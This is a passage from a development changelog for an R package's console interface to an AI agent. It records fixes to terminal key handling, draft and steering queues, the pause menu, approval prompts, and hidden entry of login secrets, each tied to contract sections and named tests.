  reads keys in character mode; its modes return after it (D-243)", "a terminal call's modes return
  after an interrupt, also one while stty sets them", "no character mode under radian, which owns
  its tty (D-243)", "a question during a terminal call reads with the saved modes, then the call's",
  "a T console's keys edit the draft on the live row; Enter steers (D-242, D-243)", "Tab sends a
  follow-up, the next prompt; Up takes it back and Ctrl-U discards it", "Up takes back the newest
  message the person queued, of either kind (D-242)", "a draft left as the REPL returns to its
  prompt is kept in the history (D-243)", and the pty cases "a terminal: the draft shows on the live
  row as text streams; Enter steers (D-243)", "a terminal: Tab queues a follow-up, a second run; Up
  takes back, Ctrl-U discards".
- Task 19: in a T console a question waits for typing to pause. Before its rows
  (`console_before_message(kind =
  "prompt")`), `console_ask_wait()` drains fd 0 into the composer and, while the last key the
  composer read is under a second old (`ask_ready()`), keeps reading every 0.05 s, the live row
  saying `question waiting`; Enter, Tab and Up keep working. The question is then drawn and read
  with the saved modes, and when it returns (`console_asked()`) the row comes back with the draft
  unchanged, so the draft shows while the approved call runs (it came back only at the next
  request). At 41452c3, `yes` typed key by key as an approval came due had the approval drawn after
  `ye`: the `s` went to the composer, and the Enter meant to queue `yes` answered the approval with
  an empty line (`Allow r? Type y, a, p or n ...`), so `yes` was never sent. A key counts from when
  the composer read it, so keys read late (after an in-process tool) can hold a question back up to
  a second. The row is drawn again when the question returns, not after each read: a question that
  asks again (an invalid answer, a paste) would draw and clear it between its rows and its chevron.
  D keeps Task 2's drain after the rows; `gptr_confirm()` and the pause menu (Task 20) do not wait.
  Contract-visible: 04 section 15.10 IC-76, IC-77 and IC-82, 03 section 6.17. Tests:
  test-console-input.R "a question is asked once no key came for a second (D-243)";
  test-console-typing.R "a terminal: a question waits a second after the last key; `yes` is no
  answer (D-243)" and the pty case B (the draft on the live row again while the approved call runs).
- Task 20: the pause menu is a console question in every console that offers it: `? Paused` and
  under its text an approval's keys row,
  `s steer · f follow-up · c continue · a abort · b background`, read at `› ` at column 0 (visual
  review: `[gptr] paused <id>: [s]teer, ...` read at `  ? `, `[b]ackground` wrapped alone, `steer> `
  and `follow-up> `, `[gptr] continuing`). The session id shows only when more than one session is
  paused. A key or its word answers and Enter alone continues. Before, any text's first letter was
  its key, so a steer typed at the new chevron, `add a legend`, aborted the run; it now gets a dim
  hint naming the keys. [s] and [f] read at the same chevron and queue as Enter and Tab do:
  `policy_enqueue()` now keeps the reader's `sent` (it was `console_keys()`'s), and blank text
  queues nothing, silently; the queue line sits right under the menu's chevron, as under an approval
  (the visual check showed it a blank row below, a block apart from the answer it confirms). The
  keys row is `ui_keys()`, which the approval uses too; its separator ends a row, so it never starts
  one. After [c], [s] or [f] the live row and a T console's draft are drawn again at once
  (`console_asked()`). Since Task 18 the composer already kept the draft through the menu (the
  plan's "today it is lost" was 0ee69a0's). Contract-visible: 04 sections 7.14 and 15.10 IC-76, 03
  section 6.2. Tests: test-console-interrupt.R "the pause menu is a console question: its keys under
  it, read at the chevron (D-243)", "in the console margin the menu's rows are an approval's, its
  prompt at column 0" and the menu's other cases; test-console-typing.R "a terminal: a draft
  survives Ctrl-C and the pause menu (P28 G, D-243)".
- Task 21: a T console's draft a run left (idle or at max_turns) stays in the composer until sent.
  It waits through the follow-ups' runs on the live row; then the reader's prompt read edits it at
  the prompt (`console_idle()`): the prompt and the draft's tail as one row, on the band as the live
  row, in character mode, drawn again after every key. Enter returns the line, echoed as a follow-up
  is, so the transcript keeps the whole line; `/`, `!`, fences and continuation reads go on through
  readline. An emptied draft hands over to readline at the same prompt; Ctrl-C keeps the draft in
  the history (`↳ kept in history ↑ · <draft>`) and hands over, and it is not the first of the two
  Ctrl-Cs that leave. Up and Ctrl-D do nothing, nor does Tab off a trigger word. This replaces
  Task 18's history entry for a draft left at the prompt; after an abort or an error the draft still
  joins the kept list. Until Task 25 bands readline's prompt, only the editor's row has the band
  (where `COLORFGBG` gives the background). Contract-visible: 04 section 15.10 IC-76, 03
  section 6.17. Tests: test-console-input.R "a draft a run left is edited at the prompt; Enter
  returns it as readline would", "an emptied draft hands over to readline at the same prompt; Ctrl-C
  keeps it first"; test-console-typing.R "a draft a run left waits for the follow-ups, then
  continues at the prompt (D-243)", "a terminal: a draft a run left continues at the prompt until
  sent (P28 I, D-243)" and the pty cases B, C and H.
- Review fixes of Tasks 16-21 (2026-10-22):
  - R.app draws no live row (`console_live_start()`): written as a run's first output, a row
    starting with `\r` gave the whole transcript the input's colour there (blue since Task 17), and
    R.app's `\r` erases a line printed just before it. Contract-visible: 04 section 15.10 IC-82, 03
    section 6.17. Tests: test-console-wait.R "R.app draws no live row: a carriage return there
    restyles what follows (review)".
  - In a T console Ctrl-C is a key the composer reads (`tty_call()` adds `-isig`): `console_keys()`
    interrupts after the keys before it (`rlang::interrupt()`, so the pause menu resumes as from
    SIGINT) and the idle editor keeps the draft. A SIGINT was lost under load (6 of 19 runs at load
    average 40-57, during a streamed answer and at the idle editor; the plan had deferred the
    fallback to Task 28 until it failed). isig is on while in-process R code runs (`tty_isig_on()`
    in `eval_open()`), so Ctrl-C interrupts the code; questions read with the saved modes.
    Contract-visible: 04 section 7.1. Tests: test-console-typing.R "Ctrl-C is a key the composer
    reads: it pauses after the keys before it (review)", "in-process R code runs with isig on, so
    Ctrl-C interrupts it (review)"; test-console-input.R "an emptied draft hands over to readline at
    the same prompt; Ctrl-C keeps it first"; the pty cases G and I.
  - A console question's read that Ctrl-C or an end of input ends (`ui_console_read()`, the pause
    menu's `console_ask()`) first ends the person's row in a T or D console, which readline leaves
    open: the live row drawn on exit wrote over `› and colour`, and TERM=dumb glued the refusal to
    it. IDE consoles end the line themselves. Contract-visible: 04 section 15.10 IC-76. Tests:
    test-console-ui.R "a terminal's question read that Ctrl-C or an end of input ends ends its line
    (review)"; test-console-interrupt.R "Ctrl-C at the pause menu's chevron ends the terminal's line
    (review)".
  - The pause menu takes a key typed before its chevron showed (`console_ask(accept)`,
    `readline_answer()`'s `accept`): under load the stty that readline waits for came after the
    person's `s`, which IC-75's stale rule then queued as a steer for the agent, and the menu read
    `use the median` as an invalid key. Text read too soon that is no key is kept in the history,
    never sent; [s] and [f] take their text whenever it was typed. Every console question switches
    to the saved modes before its rows (`tty_question()`), so readline starts as soon as the
    question shows. Contract-visible: 04 sections 7.1 and 15.10 IC-76. Tests:
    test-console-interrupt.R "a key typed before the menu's chevron showed answers it; other text is
    kept (review)"; test-console-typing.R "a terminal call's question reads in the saved modes from
    before its rows (review)".
  - A free-text answer to a choice or an input whose first word names a console command (`/exit`,
    `/help mode`; `ui_console_command()`) waits for the next prompt as a line typed during the run
    does, and the question reads again: `/exit` typed at the ask tool's question went to the model
    as the answer. A path such as `/tmp/fit.rds` names no command and stays an answer, the reason
    visual review finding 36 was not taken. Contract-visible: 04 section 15.10 IC-77. Tests:
    test-console-ui.R "a console command typed as a free-text answer waits for the next prompt
    (review)".
  - The pause menu's [b] speaks as the menu does:
    `  in the background · !!gptr::gptr_wait(gptr::gptr_last())
    continues it here` dim (Task 51), then a blank row before the prompt, the service's one-time
    experimental notice dim too, or `  cannot run in the background · <why>` in red; it was
    `[gptr] running in the background;
    gptr_wait() brings it back` in ink, right on the next prompt. Contract-visible: 04 section 15.10
    IC-76. Tests: test-console-interrupt.R "[b]ackground hands a foreground run to bg.register (P21)
    and resumes", "a [b]ackground refusal is a notice and the menu asks again".
  - The live row counts a character outside ASCII as two columns only in a CJK locale (`LC_CTYPE`
    `ja`, `ko`, `zh`), whose terminals draw East Asian ambiguous widths wide (`live_fit()`);
    elsewhere R's widths. Counting the style table's own glyphs two cut rows that fitted: at 60
    columns `▌ thinking 25s   enter steer · tab
    follow-up · ctrl-c pause` (59 columns) became `ctrl-c…`. Contract-visible: 04 section 15.10
    IC-82. Tests: test-console-input.R "the live row says what the run does, its queue and the
    person's draft (D-243)", "in a CJK locale every character outside ASCII counts two columns
    (D-243)".
  - A question asks again in one style: every re-ask row is dim at column 4, under the question's
    text as its keys row (`ui_hint()`): the approval's `Not an answer`, hint,
    `a and p are not offered` and 5-tries rows (ink at column 2, under the `?`, louder than the
    question), a choice's `Not an answer. Type a number[, or your own
    answer].` (`Please enter one of the numbers shown.` in ink), a paste's notice and the pause
    menu's hint (dim at column 2). Contract-visible: 04 section 15.10 IC-76 and IC-77. Tests:
    test-console-ui.R "every question asks again in one style: dim rows at column 4 (review)" and
    the re-ask expectations; test-console-interrupt.R's menu block.
  - The live row's key hint has one grammar, the key and its verb as the composer's keys read
    (`enter steer ·
    tab follow-up · ctrl-c pause`): without a composer `· ctrl-c pause` or `· esc stop` (it was
    `pauses`, `stops`), so TERM=dumb, RStudio, Positron and the terminals read as one design.
    Contract-visible: 04 section 15.10 IC-82, 03 section 6.17. Tests: the live-row rows of
    test-console-input.R, test-console-wait.R, test-console-notice.R, test-console-render.R and
    test-console-spinner-*.R.
  - The pause menu's [s] and [f] read their text under their own title, `  ? Steer` or
    `  ? Follow-up`, so every chevron hangs under a `?` title (after `› s` a bare `›` looked like
    the menu asking again after an invalid key), and the queue line leaves the text out, `↳ steer`,
    as the text is on the row above (it showed three times within 15 rows). `the$echoed` now holds
    the text such a line shows in place of the person's. Contract-visible: 04 section 15.10 IC-76.
    Tests: test-console-interrupt.R "steer and follow-up queue the text with source pause_menu
    (IC-55)", "in the console margin the menu's rows are an approval's, its prompt at column 0";
    test-console-typing.R "pause-menu text passes the input event with source steer".
  - The live row's collapse drops whole terms before it cuts text: the hint's terms from the right
    (`ctrl-c pause`, `tab follow-up`, `enter steer`; the queue view's `↑ edit`), then
    `question waiting`, then `<n> queued`; only then is the queued message cut, keeping its head,
    down to the block and the time. Cutting characters ended a whole message in `…`
    (`↳ follow-up · then save the plot as plot.png…` at 80 columns, where only ` · ↑ edit` was
    dropped) and cut keys from their verbs (`ctrl-c…`). Contract-visible: 04 section 15.10 IC-82.
    Tests: test-console-input.R "the live row says what the run does, its queue and the person's
    draft (D-243)".
  - In an IDE console (class L) an invalid approval answer of several words adds
    `A draft typed during the run
    joins your answer; clear the line first.`: RStudio keeps a draft typed while R was busy on its
    input line, so the person's `y` became `and label the axesy`, and the hint named the question
    but not the cause. The row states the rule (steering review: it said the text was still on the
    input line, false for text typed at the question; the reader cannot tell the two apart, and an
    answer ending in a key, as `okay` does, is no sign of a draft). Such an answer still counts as
    one of the 5 tries, as visual review Fix 11 kept: not counting it would let a question run
    forever. The cure names no key: Esc at RStudio's readline interrupts R. Contract-visible: 04
    section 15.10 IC-77. Tests: test-console-ui.R "in an IDE console an answer of several words
    names the draft left on the input line", "an IDE console's draft row is a rule, not a claim
    about this answer (steering review)".
  - A CLI route's steer prints its queue line, ` · after the CLI's answer`, in a T console while the
    live row is up too: the row is the queue view there, so the plan's caveat was never shown and a
    terminal user was not told the steer waits for the CLI's whole answer. Contract-visible: 04
    section 15.10 IC-76. Tests: test-console-typing.R "a T console's steer on a CLI route still says
    it waits for the CLI's answer (review)".
  - In Positron's console the live row says `· ctrl-c steer`: Positron holds what is typed while
    peter works (steers, drafts and follow-ups stayed as pending input through the approval, the
    question and peter's own prompts, never delivered) and clears it at Ctrl-C, so the menu's s and
    f are the only way to steer there; ?peter no longer says Positron keeps typed lines for the next
    input. Contract-visible: 04 section 15.10 IC-82, `?peter`. Tests: test-console-wait.R "an IDE
    console's row says what its key does and where typed lines go".
  - The idle editor's row escapes the draft as the live row does (`live_text()`, rule C1): a pasted
    bidi override or zero-width character was written raw at the prompt while the live row showed
    `<U+202E>`. Tests: test-console-input.R "a draft a run left is edited at the prompt; Enter
    returns it as readline would".
  - The live row is drawn in the console's colours (`console_colors()`), also from inside an
    evaluation, whose options say 1 colour: a redraw caused by a notice or a sub-agent line from the
    agent's `r` code wrote the block and the words in full ink. Tests: test-console-input.R "the
    live row keeps the console's colours when drawn inside an evaluation (review)".
  - With a draft on the live row the status is padded to the widest it was this run (`status_w`,
    kept by `console_live()`), so the person's text moves right at most a few times a run and never
    back; it jumped 7 columns left when `thinking 17s` became `r 15s` and back 0.3 s later.
    Contract-visible: 04 section 15.10 IC-82. Tests: test-console-input.R "the draft keeps its
    column as the status changes; the status only widens (review)".
  - While the `r` tool evaluates in this process the live row has no clock and, with an empty draft,
    says `▌ r ·
    keys show when r returns`: the reactor cannot tick or read keys then, so the row read `r 0s`
    through a 6 s call and showed none of the keys typed, which invited typing twice.
    Contract-visible: 04 section 15.10 IC-82. Tests: test-console-input.R "while R code runs in this
    process the row has no clock and says keys wait (review)"; test-console-wait.R "the live row
    replaces the old waiting text, at column 0 (D-243)".
  - The idle editor's kept draft line, at Ctrl-C or an end of input, is followed by a blank row, so
    the prompt keeps the blank row above it it has after every run (it sat right under
    `↳ kept in history ↑ · ...`). Contract-visible: 04 section 15.10 IC-76. Tests:
    test-console-input.R "an emptied draft hands over to readline at the same prompt; Ctrl-C keeps
    it first"; the pty case I.
  - At the idle editor a cursor key (Left, Right, Home, End, Ctrl-A, Ctrl-E) hands the draft to
    readline as Ctrl-C does: kept in the history (`↳ kept in history ↑ · <draft>`) and recalled with
    Up and readline's full editing. The editor dropped them silently, so three Lefts then `X` gave
    `...gearX`. A cursor index drawn with carriage returns stays out of scope (Out of scope: cursor
    movement inside the composer). Contract- visible: 04 section 15.10 IC-76. Tests:
    test-console-input.R "an emptied draft hands over to readline at the same prompt; Ctrl-C keeps
    it first".
  - A Tab or Up that ends a key batch without a newline acts as the key after the batch's text
    (`console_compose()`): keys typed during an in-process tool are read as one batch when it
    returns, so `then
    plot` and Tab became a literal tab in the draft, and Ctrl-U then Up lost the Up. A Tab inside
    text stays text; at the idle editor a Tab off a trigger word still does nothing.
    Contract-visible: 04 section 15.10 IC-76. Tests: test-console-input.R "Up on an empty draft
    takes back; as a batch of its own or its end (review)", "Tab completes a trigger word and never
    queues it; other drafts go as the other kind", "a draft a run left is edited at the prompt;
    Enter returns it as readline would".
- Steering review fixes (2026-10-22):
  - RStudio and R.app offer the pause menu (`console_menu_available()`: `rstudio`, and
    `.Platform$GUI` AQUA): abort-only there, a steer typed during a run could only be the next
    prompt, and RStudio hides an entered line at its next output. Resuming works in both (plain-R
    probes; the whole menu flow in a new RStudio 2026.09 and a new R.app instance). A line entered
    during a run is still the next prompt unless a question reads it, one line one prompt; RStudio's
    live row says so, `▌ thinking 12s · esc pause · typed lines run next` (`typed` in
    `console_live_state()`, the first term the collapse drops), and the banner says
    `Esc pauses an answer`. In RStudio an Esc first closes RStudio's own completion list, if open,
    then clears a line being typed, and only then pauses, so the menu reads at an empty input line.
    Windows' Rgui stays abort-only. Contract-visible: 03 section 6.2, 04 sections 7.14
    (`with_interrupt_policy()`) and 15.10 IC-82. Tests: test-console-interrupt.R "RStudio's console
    offers the pause menu; its s steers the run (steering review)", "the policy is abort-only where
    resuming is unverified (Rgui, Jupyter), not in R.app"; test-console-input.R "the live row says
    what the run does, its queue and the person's draft (D-243)"; test-console-repl.R "the banner
    names the console's key; no pause is promised where none is (review)"; test-console-wait.R "an
    IDE console's row says what its key does and where typed lines go".
  - Positron's live row reads `▌ thinking 2s · ctrl-c, then s, to steer` (was `· ctrl-c steer`), and
    where the menu is offered the console's banner adds
    `Text typed while peter works waits as R code; Ctrl-C, then s,
    steers.`: Positron's console holds what is typed while peter works as R code, cleared at Ctrl-C
    or run after `peter()` returns (a parse error), so it never reaches the agent, and the old term
    let the person take their text for sent. gptr reads nothing of Positron's input (no parser, no
    poller); a one-shot `peter("...")` has no banner, so the row is the cue there. The term goes
    whole below about 40 columns, as every term does. Contract-visible: 04 section 15.10 IC-82.
    Tests: test-console-input.R "the live row says what the run does, its queue and the person's
    draft (D-243)", "Positron's row says Ctrl-C, then s, steers there (steering review)";
    test-console-repl.R "in Positron the banner says typed text waits as R code (steering review)";
    test-console-wait.R "an IDE console's row says what its key does and where typed lines go".
  - A question waits three seconds after the last key while the composer holds a draft, a second
    otherwise (`ask_ready(last_key, now, draft)`), and one drawn over a draft writes a dim row above
    its chevron, `↳ draft kept · <the draft's tail> · back after your answer`. With a half-typed
    draft and a pause of a second the question cleared the live row, the only place the draft
    showed, and the rest of the sentence became its answer (an ask got `loess fit`; an approval read
    ` no more than 5 bins` as a denial). Enter or Ctrl-U empties the draft, so a sent or cleared
    draft asks after a second. D and L consoles are unchanged. Contract-visible: 04 section 15.10
    IC-76 and IC-77. Tests: test-console-input.R "a question is asked once no key came for a second
    (D-243)"; test-console-ui.R "a question drawn over the composer's draft says where it went
    (steering review)"; test-console-typing.R "a terminal: a question waits a second after the last
    key; `yes` is no answer (D-243)", "a terminal: a question never takes the line typed ahead of it
    (P28 B, C, H)".
  - A batch read on the polling beat that holds newlines and ends in text is a paste and stays one
    draft (`console_compose(..., paste)`; leading blank lines dropped), which Enter sends as one
    message, as at the idle prompt: during a run a paste without a final newline was split, its head
    delivered alone as a steer (two model requests for one message) and its last line kept as the
    draft. No person types a newline and more inside one 50 ms read, so `console_keys()` passes TRUE
    when the reader read at most 0.2 s before (`rd$polled`, empty reads included); the idle editor
    always; the background probe never. A run's first read and keys piled up during an in-process
    tool keep the old rule, so `do X`, Enter, `then Y` typed during a tool still sends `do X`.
    Bracketed paste was rejected: new terminal state for every mode switch and question.
    Contract-visible: 04 section 15.10 IC-76. Tests: test-console-input.R "a batch read on the
    polling beat that ends in text is a paste: one draft (review)"; test-console-typing.R "keys read
    on the polling beat are a paste; after a stall they are typed (review)", "a terminal: a paste
    during a run is one draft; Enter sends it as one steer (review)"; test-console-repl.R "a macOS
    terminal: a paste is one turn, a fence echoes once, Ctrl-D never hangs".
  - The keys a T console's composer reads in the same read as its Ctrl-C answer the pause menu and
    then its text question (`rd$after_interrupt`, `console_ahead()`, read first by `console_ask()`;
    the answer echoed at the chevron): they were dropped, so under load Ctrl-C, `s` and Enter in one
    read lost the `s`, and the steer then typed at the menu was lost as well. Lines before an
    answer, and text without one, are kept in the history; what the menu leaves the composer reads
    once it resumes (so it is typed after the menu, never behind keys typed later), and after [a] it
    is the draft at the next prompt (`console_send()`), so a stale tail never answers a later menu.
    Text typed at the menu that is no key is kept in the history in an interactive R, as an approval
    keeps a non-answer, under `Not a key: '<text>' (kept in history).` above the keys hint, and is
    never sent: free text at the menu stays no steer (Task 20's rule; reversing it is the
    maintainer's call). An unterminated key read with the Ctrl-C is kept, no answer: readline cannot
    be pre-filled. Contract-visible: 04 section 15.10 IC-76. Tests: test-console-typing.R "Ctrl-C is
    a key the composer reads: it pauses after the keys before it (review)", "keys read with Ctrl-C
    that no question took wait at the prompt (steering review)", "a terminal: keys read with Ctrl-C
    answer the pause menu (steering review)"; test-console-interrupt.R "keys read with Ctrl-C answer
    the pause menu and its text question (steering review)", "the pause menu is a console question:
    its keys under it, read at the chevron (D-243)".
  - While the `r` tool evaluates in this process the live row says `keys wait` with a draft too, a
    status word after `r` and before the queue (`▌ r · keys wait · 1 queued   › p1 third line`);
    only an empty draft had a cue (`keys show when r returns`), so the row with a draft, kept from
    before the call or over a question, stayed the same while further keys did not show, which
    invited typing them again. The cue goes whole before the draft's tail is cut, and the frozen row
    is still drawn once. Contract-visible: 04 section 15.10 IC-82. Tests: test-console-input.R
    "while R code runs in this process the row has no clock and says keys wait (review)", "a leading
    ! takes the chevron's place; / and ! drafts say when they run (D-244)".
  - During a sub-agent the live row ticks and shows the queue view: the sub-agent is a `peter()`
    call in the parent's `r` code, whose run reads and draws the keys, yet the row took the parent's
    frozen `r` call and said `keys show when sub-agent '…' #1 returns` (the label twice), without a
    clock, the queued message hidden. `console_live_state()` reads frozen from the sub-agents while
    one shows (`console_kids()`), the row's task draws while one shows, a sub-agent's `r` call
    freezes its own record and draws the row once, and the cue names the tool,
    `keys show when r returns`. A tool start only freezes (an `r` call), so a call nested in `r`
    code, now seen at its start, does not unfreeze its record. Contract-visible: 04 section 15.10
    IC-82. Tests: test-console-input.R "during a sub-agent the row ticks and shows the queue; keys
    wait in its r call"; test-console-typing.R "a terminal: during a sub-agent the row ticks and
    steers; its r call waits (review)".
  - Keys typed as the idle editor hands over to readline are not echoed before its prompt (the open
    finding of the review of Tasks 16-21: `/expeter[edits]> /exit`). The editor restored the saved
    modes, echo on, before readline took the terminal. Where R's readline reads the tty,
    `console_idle()` now leaves the call's modes (`rd$handed`) and the reader restores them as its
    last step before `gptr_readline()`, the prompt starting with `\001\r\033[K\002`, which erases a
    key echoed in the moment left. Echo is not left off for readline: both readline libraries read
    the ECHO flag when they start and would then draw nothing typed. Contract-visible: 04
    section 15.10 IC-76. Tests: test-console-input.R "a hand-over keeps the editor's modes until
    readline is called, which erases the row"; test-console-typing.R "a terminal: keys typed as the
    idle editor hands over show after the prompt only".
  - A secret question reads without echo where R reads its own terminal (cheat-sheet review findings
    50 and 59, unit auth-2): `ui_console_read()` took `secret` and ignored it, so outside RStudio
    `gptr_login()`'s key entry, the MCP bearer-token prompt and the client-id prompt showed the key
    as typed, left in the scrollback, though `?gptr_login` and the sheet promise masked entry. In a
    T or D console `tty_secret()` gives the modes to come back to (a console call's saved ones, else
    `stty -g`) and `gptr_readline(hide = )` sets `-echo` as the last mode before readline, after its
    own restore, and restores the modes first on exit, an interrupt too; GNU readline and libedit
    read the ECHO flag when they start and then draw nothing typed, so the newline of Enter is
    written after the answer. Where R reads no terminal or stty fails (R.app, Windows, IRkernel,
    radian; RStudio, and Positron with rstudioapi installed, ask in their own dialog,
    `rstudioapi::askForPassword()`, as before), secret entry is refused before reading (#104; it
    first said once that the console shows the key as typed), and the refusal names
    `gptr_env(path)` or a remembered login made once in RStudio or terminal R on Unix (1.0.1 lane
    B). R's history never held a `readline()` answer. Contract-visible: 04 section 15.10 IC-77.
    Tests: test-console-ui.R "a terminal reads a secret with its echo off, then restores it
    (cheat-sheet review)", "secret reads refuse consoles without hidden input before reading", "a
    terminal: gptr_login() reads a key without showing it (cheat-sheet review)".
- Cheat-sheet review (2026-10-23, console-1): the first-use setup menu adds
  `4  Cancel and return to R`, its default, so its hint reads
  `Choose a number; Enter = Cancel and return to R` and Enter cancels at once; before, it had no
  default, and Enter or `0` asked again, five times under `Not an answer. Type a
  number.`, and then cancelled. A choice's fifth invalid answer writes
  `No valid answer after 5 tries;
  cancelled.` in place of one more `Not an answer`, as an approval's refusal does. Contract-visible:
  04 sections 6.1.1 (setup) and 15.10 IC-77. Tests: test-console-setup.R "the console menu offers
  Cancel, and Enter chooses it (cheat-sheet review)", "a call with a prompt resolves its model and
  never shows the setup menu"; test-console-ui.R "a choice ends after five invalid answers, saying
  it is cancelled (cheat-sheet review)".
- Cheat-sheet review (2026-10-23, sessions-16): an approval's `n <text>` reaches the model as the
  person's instruction,
  `The user declined this call and said: "<text>". This is the user's own instruction: do that
  instead; any call it needs is approved separately.`; before,
  `Permission denied: <text>. Explain what you need or
  choose another approach.`, which GPT, Claude and qwen read as the harness's refusal (13 of 13 runs
  did not do it). An answer's `feedback` is only what the person typed; the UI's own denials (a
  failing dialog, five invalid answers, a scripted UI out of answers, a parked background ask) are
  its new `reason`, a worker's parent relays its gate's denial as `reason`, so a policy is never
  quoted as the user. Every other denial reads as before. Also on a call served to a CLI route in a
  live run, which asks the person too (the unit had excluded it as getting no reply).
  Contract-visible: 04 sections 9.2, 10.2 row 22, 11.11, 15.10 IC-77; 03 section 6.8.3. Tests:
  test-agent-dispatch.R "a denial with the person's text tells the model it is theirs (cheat-sheet
  review)", "the model reads n <text> as the person's; the next call is asked (cheat-sheet review)";
  test-subagent-worker.R (both relay tests); test-mcp-server.R "a served call the person denies with
  text says it is theirs (cheat-sheet review)".
- Review fixes of Tasks 22-27 (2026-10-23):
  - A D console's drain at a question erases the row before what it writes when it read a partial
    line, as the D live row does: the question's rows turned the echo back on, and the terminal had
    echoed the keys typed after that at column 0, so the kept line read
    `reams↳ kept in history ↑ · s2 while the answer streams`. Contract-visible: 04 section 15.10
    (the drain, Task 2). Tests: test-console-typing.R "a question drains fd 0 before it reads: lines
    steer, a partial line is kept".
  - A secret read in Emacs' comint (M-x shell, ESS: `INSIDE_EMACS` names it) is no hidden read
    (`tty_secret()` gives NULL), so it is refused before reading, as on other consoles without
    hidden input (#104): comint's buffer shows the text and keeps it in its input ring whatever the
    tty's echo, while gptr set `-echo` there and said nothing. Contract-visible: 04 section 15.10
    IC-77. Tests: test-console-ui.R "secret reads refuse consoles without hidden input before
    reading".
  - The width the live row pads its status to (`status_w`) counts the lasting words only, not
    `keys wait` or `question waiting`, which go when `r` returns or the question is asked: one row
    with both kept every later draft of the run 20 columns from its status
    (`▌ thinking 27s                       › then save ...`). Contract-visible: 04 section 15.10
    IC-82. Tests: test-console-input.R "the draft keeps its column as the status changes; the status
    only widens (review)", "a leading ! takes the chevron's place; / and ! drafts say when they run
    (D-244)".
  - Code the pause menu resumed during an `r` call keeps its block: where a tool is on the stack
    (`run_current()`; an approved call's last block is its ask, so the block's kind cannot tell),
    its further output (the evaluator's tee, which writes no block gap) sits one blank row below the
    menu and its `done · 4.8 s` joins it, where the output ran on from the menu's last row
    (`↳ steer`, then `Min. 1st Qu. ...`) and a blank row cut `done` off. Contract-visible: none.
    Tests: test-console-interrupt.R "the output of resumed code and its result stay one block below
    the menu (review)".
  - A line the keys read with Ctrl-C begin without ending begins the answer of the question that
    reads next (`console_ahead()` leaves it in `after_interrupt`, `console_ask()` shows it after the
    chevron and puts it before the read's text): `s` then a later Enter answers `s`, and
    `use the med` then `ian` steers `use the median`. It went to the history, so the read took only
    the rest and `ian` was queued as the steer. Contract-visible: 04 section 15.10 IC-76. Tests:
    test-console-interrupt.R "keys read with Ctrl-C answer the pause menu and its text question
    (steering review)", "a line begun with Ctrl-C begins the answer the question reads (review)".
  - The row above a question's chevron that names a T console's draft puts the person's text last,
    its head kept as a queue line keeps it,
    `↳ draft kept, back after your answer · and label the ax…` (`ui_draft_kept()`); it was
    `↳ draft kept · …bel the axes · back after your answer`. The pause menu writes it too, above its
    chevron and above its `? Steer` or `? Follow-up` text's: the menu hid the draft without a word,
    and a person who retyped it had it queued twice. Contract-visible: 04 section 15.10 IC-76.
    Tests: test-console-ui.R "a question drawn over the composer's draft says where it went
    (steering review)"; test-console-interrupt.R "the pause menu and its text question say a T
    console's draft is kept (review)"; test-console-typing.R (the pty case's rows).
  - On a narrow live row a sub-agent's label gives way to its number first, `sub-agent #1 4s`
    (`short` in `console_live_state()`), before the person's queued text is cut or the hint dropped,
    and a bare clock is not padded to the run's widest status: at 60 columns the row read `▌ 4s`
    padded beside a draft, cut `↳ steer ·
    s1…`, or lost `keys show when r returns` in the sub-agent's own `r` call. Contract-visible: 04
    section 15.10 IC-82. Tests: test-console-input.R "a sub-agent's long label gives way to its
    number before the person's text (review)", "during a sub-agent the row ticks and shows the
    queue; keys wait in its r call".
  - The live row's freeze is the `r` call's (`rec$frozen` holds its id): a nested call's end no
    longer clears it while the code runs, and a question waiting shows the clock and the keys, since
    it reads them; the approval of the `r` call comes after its start event, so the row said
    `keys wait` while Enter, Tab and Up worked. Contract-visible: 04 section 15.10 IC-82. Tests:
    test-console-input.R "while R code runs in this process the row has no clock and says keys wait
    (review)", "the r call's own end unfreezes the row, not a nested call's (review)".

- Live dogfood fixes (Task 28, 2026-10-23): Task 32: a batch on the polling beat is a paste only
  when it holds more keys than a person types since the reader's last read, one in 30 ms plus one.
  The steering review's premise, that no person types a newline and more inside one read, failed
  under load: reads came late, two keys each, and `steer six: red car`, Enter, `draft six` stayed
  one two-line draft (S6 on claude-cli, codex and Bedrock Opus 4.8 at load average 80-180).
  Contract-visible: 04 section 15.10 IC-76. Tests: test-console-typing.R "keys read on the polling
  beat are a paste; after a stall they are typed (review)".

- Live dogfood fixes (Task 28, 2026-10-23): Task 34: the pause menu takes the call's modes back on
  every exit (`on.exit(tty_question(FALSE))`), its abort too. After `a` the run's stop ran in the
  menu's saved modes, echo on: on codex, whose stop takes about a second, Up typed then showed
  `^[[A` on a row of its own above the status line. Contract-visible: 04 section 5 `tty_question()`
  row. Tests: test-console-interrupt.R "an abort at the pause menu takes the call's modes back
  before the run stops (Task 34)".

- Live dogfood fixes (Task 28, 2026-10-23): Task 35: a Tab or Up that ends a read right after a
  newline is a key of its own, after the message the newline sent (`console_keys()`);
  console_compose() acts once a batch, so it dropped such an Up. In S4 on Versa GPT-5.6, Bedrock
  Opus 4.8 and codex, `s2: cylinders`, Enter and Up 40 ms apart shared a read: Up took nothing back
  and the edit became a third steer. Contract-visible: 04 section 15.10 IC-76. Tests:
  test-console-typing.R "keys read on the polling beat are a paste; after a stall they are typed
  (review)".

- Live dogfood fixes (Task 28, 2026-10-24): Task 39: a gptr message is also an `rlang_message`.
  RStudio 2026.09's global message handler (`console_highlight_conditions`, default on) writes every
  other message to stderr in its own box and muffles it, so gptr's display, which clears the live
  row and keeps the margin, never ran: the stale row stayed above the boxed notice.
  Contract-visible: 04 section 2 message classes. Tests: test-console-message-stream.R "a console
  handler that takes every non-rlang message leaves gptr's display alone".
- Final visual loop, round 1 (2026-10-24): Task 46: the approval's `?` view wraps every row to the
  console under its own text and cuts none: prose at column 2, a change row after its sign, code at
  column 6, a flagged call under its call, a key's words under its words (`console_hang()` keeps a
  row's spaces). At 60 columns a long change row and a flagged call ran past the edge, and the
  terminal continued them at column 0. Contract-visible: 04 section 15.10 IC-82 (the `?` view).
  Tests: test-console-ui.R "the ? view wraps its rows to the console, each under its own text
  (visual round 1)".
- Final visual loop, round 1 (2026-10-24): Tasks 47 and 53: after the pause menu's [b] the answer's
  cut row comes first, then a blank row and the background service's notices with the background row
  as one dim block; on a refusal the notices come before the red row. The notices were written as
  the service gave them, so the answer's tail floated between two halves of the status block.
  Contract-visible: 04 section 15.10 (the pause menu). Tests: test-console-interrupt.R "[b]ackground
  hands a foreground run to bg.register (P21) and resumes".
